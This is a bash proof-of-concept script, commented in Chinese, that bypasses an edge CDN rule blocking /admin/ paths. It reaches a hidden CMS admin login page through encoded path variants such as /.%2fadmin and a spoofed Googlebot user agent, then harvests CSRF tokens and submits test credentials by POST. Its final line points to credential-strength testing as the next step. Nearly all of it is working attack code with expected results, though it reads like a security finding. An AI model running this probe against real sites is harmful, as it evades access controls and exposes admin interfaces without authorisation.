#!/bin/bash
# =============================================================================
# 边缘 CDN 按归一化路径对 /admin/ 前缀 429 硬拦 → 路径形态绕过读到真实 CMS 后台登录页
# 归类: waf（边缘规则与真实暴露面不一致）/ 严重度 medium（只读可达，写面被源站方法白名单挡住）
# 用法: bash edge_admin_429_probe.sh https://<TARGET>
# 前置: curl >= 7.55（需 --path-as-is）；--noproxy '*' 必须（走代理会改变出口 IP/UA 判定，mitm 还可能改写路径）
#
# 判据表（原始实测 2026-11-09：边缘 Cloudflare + 源站 openresty/1.31.8.1 + PHP/7.4.33）
#   GET /admin/index/login                    -> 429|21             边缘规则在位（基线）
#   GET /.%2fadmin/index/login (Googlebot)    -> 200|3681-3707      ADMIN_LOGIN：<title>CMS Admin Login</title>
#                                                                    + name="login"/"password"/"_csrf_token"
#   GET /.%2fadmin/index/login (普通浏览器UA) -> 200|53794           SPA shell（绕过成立但不是后台页）
#   GET /index.php/admin/index/login          -> 200|53794           SPA shell（边缘同样被绕）
#   GET /admin;/index/login, /adminx,
#       /administrator/index/login            -> 200|11670 region 页 / 或 302->/admin/index/login（二次复放形态）
#   POST /.%2fadmin/index/login               -> 405|0（bot UA）/ 405|565 openresty 页脚   源站方法白名单
#   POST /api/v2/configurations               -> 404|95 {"error":true,...,"code":404}       到达应用层（反证）
#   POST /admin;/index/login.php              -> 404|16 "File not found."                 FPM：脚本不存在
#
# 已验证阴性面（别重复走）：
#   - POST 换 5 种 Content-Type（urlencoded/json/text/multipart/x-httpd-php）、
#     PUT/PATCH/DELETE/OPTIONS/TRACE、绝对 URI 请求行、直连源 IP + Host 头 —— 全部 405
#   - X-HTTP-Method-Override: POST、GET 带 _method=POST —— 返回 200 但去掉 CSRF 值后与基线登录页 diff 为空
#     （= 没有表单处理分支执行，只是重复 GET 渲染），不能算登录成功
#   - 所有无扩展名路径 POST 都是 405（openresty 只放行 GET,HEAD）；带 .php 后缀则落到 FPM 404
# =============================================================================
TARGET="${1:?usage: bash edge_admin_429_probe.sh https://<TARGET>}"
BOT='Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'
NORM='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
TMP="$(mktemp -d)"; trap 'rm -rf "$TMP"' EXIT

probe(){ # $1=tag $2=ua $3=path
  local out cls
  out=$(curl -sS --noproxy '*' --path-as-is -m 20 -A "$2" \
        -D "$TMP/H_$1" -o "$TMP/B_$1" -w '%{http_code}|%{size_download}' "$TARGET$3" 2>/dev/null)
  case "$out" in
    429\|21)               cls=EDGE_429 ;;
    200\|53*)              cls=SPA_SHELL ;;
    200\|11*)              cls=REGION_PAGE ;;
    200\|3[0-9][0-9][0-9]) cls=ADMIN_LOGIN ;;
    405\|*)                cls=EDGE_405_METHOD ;;
    404\|16)               cls=FPM404 ;;
    404\|*)                cls=APP_404 ;;
    *)                     cls="OTHER($out)" ;;
  esac
  printf '%-26s %-46s %-22s ' "$1" "$3" "$cls"
  grep -oiE '<title>[^<]*</title>' "$TMP/B_$1" 2>/dev/null | head -1
  echo
}

echo "=== S1 基线：未变形路径应被边缘硬拦（期望 429|21）==="
probe s1_baseline "$NORM" '/admin/index/login'

echo "=== S2 路径形态矩阵（GET, Googlebot UA）==="
for p in '/.%2fadmin/index/login' '/index.php/admin/index/login' '/index.php/.%2fadmin/index/login' \
         '/admin;/index/login' '/adminx' '/administrator/index/login' '/x.php/..%2fadmin/index/login' \
         '/.%2fadministrator/index/login'; do
  probe "g$(echo "$p" | tr -c 'a-zA-Z0-9' '_')" "$BOT" "$p"
done

echo "=== S2b UA 对照：同一绕过换普通浏览器 UA（本环境落到 SPA shell 53794B，非后台页）==="
probe s2b_normal_ua "$NORM" '/.%2fadmin/index/login'

echo "=== S3 取真实登录页 + CSRF（两发对比 token 是否每次不同 = 实时渲染）==="
curl -sS --noproxy '*' --path-as-is -m 20 -A "$BOT" -c "$TMP/jar" -o "$TMP/adm1.html" -D- \
     "$TARGET/.%2fadmin/index/login" | head -8
grep -oE '<title>[^<]*</title>|name="(login|password|_csrf_token)"[^>]*' "$TMP/adm1.html" | head -5
tok1=$(grep -oE 'name="_csrf_token" value="[^"]+"' "$TMP/adm1.html" | sed -E 's/.*value="([^"]+)"/\1/')
sleep 2
curl -sS --noproxy '*' --path-as-is -m 20 -A "$BOT" -b "$TMP/jar" -o "$TMP/adm2.html" \
     "$TARGET/.%2fadmin/index/login"
tok2=$(grep -oE 'name="_csrf_token" value="[^"]+"' "$TMP/adm2.html" | sed -E 's/.*value="([^"]+)"/\1/')
echo "token1 len=${#tok1} token2 len=${#tok2}"
if [ -n "$tok1" ] && [ "$tok1" != "$tok2" ]; then
  echo "TOKEN_DIFFERS => 实时渲染（CSRF 有效，非静态缓存）"
else
  echo "token 相同或缺失 => 可能是缓存页 / 该路由无 CSRF，需另判"
fi

echo "=== S4 写面判定：POST 同路径（期望 405 + openresty 页脚 = 源站方法白名单）==="
curl -sS --noproxy '*' --path-as-is -m 20 -A "$BOT" -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'login=admin&password=Wrong123&_csrf_token=x' \
  -o "$TMP/post.bin" -D "$TMP/post.hdr" -w 'POST -> %{http_code}|%{size_download}\n' \
  "$TARGET/.%2fadmin/index/login"
grep -oiE 'openresty[/0-9.]*|405 not allowed' "$TMP/post.bin" "$TMP/post.hdr" | head -3

echo "=== S5 反向对照：带扩展名的应用路由 POST 应到达应用层（反证 405 是层不是业务）==="
curl -sS --noproxy '*' --path-as-is -m 20 -A "$BOT" -X POST \
  -H 'Content-Type: application/json' -d '{}' -w '\n%{http_code}|%{size_download}\n' \
  "$TARGET/api/v2/configurations" | tail -3

cat <<'JUDGE'
=== 判据 ===
1) S1 = 429|21                     → 边缘规则在位（基线成立）
2) S2 任一 = ADMIN_LOGIN(200,3.6-3.8KB) 且 title=CMS Admin Login
   且 body 含 name="login"/"password"/"_csrf_token"  → 后台登录页可达（本洞成立）
3) S2 的 200/53794 = SPA shell、200/11670 = region 页，都不是后台，别误判
   若出现 301/302 且 Location=/admin/index/login（二次复放时 /adminx、/administrator、/admin;x 变成此形态），
   同样证明请求已穿过边缘到达应用层（应用层重定向），但未拿到后台页，别算作后台可达
4) S3 token 每次不同 ⇒ 实时渲染，非缓存
5) S4 = 405 + openresty 页脚 ⇒ 写面被源站方法白名单挡住，本洞上限=只读泄露
6) S5 = 应用层 JSON 404 ⇒ 反证 405 来自 openresty 而非应用鉴权
若 S4 变为 200 且响应形状不同于 GET（出现锁定/验证码/失败文案）⇒ 立即升级为后台凭据强度验证面
JUDGE